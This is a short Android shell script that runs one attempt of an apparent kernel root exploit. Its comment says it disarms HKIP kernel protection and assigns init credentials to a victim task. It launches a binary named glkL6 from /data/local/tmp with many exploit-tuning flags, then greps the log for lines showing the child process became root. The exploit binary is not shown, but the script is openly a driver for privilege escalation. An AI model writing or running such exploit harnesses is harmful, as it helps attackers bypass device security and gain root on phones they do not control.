#!/system/bin/sh
# One L5 attempt: HKIP pid0 disarm + cred=init_cred on the victim, then the
# normal W3/handoff chain.  $1 = tag
cd /data/local/tmp || exit 1
TAG=${1:-a}
LOG=/data/local/tmp/l5_$TAG.log
env GLK_L5=1 \
    GLK_CLEAN=1 GLK_OWNER_ZERO=1 GLK_RELEASE_PIPE=1 GLK_FAKE_TOP=1 \
    GLK_ONE_CALL=1 GLK_NO_FALLBACK=1 GLK_TASK_OWNER=1 GLK_ONE_SHOT=1 \
    GLK_DRIVE=1 GLK_ARM_CHILD=1 \
    timeout 240 ./glkL6 --load-prebuilt-profile ./profile.bin > "$LOG" 2>&1
echo "tag=$TAG rc=$?"
echo "--- L5 / W2 lines ---"
grep -E 'L5|W2h|child_pid|child uid|child is root|retiring|handoff' "$LOG" | tail -40
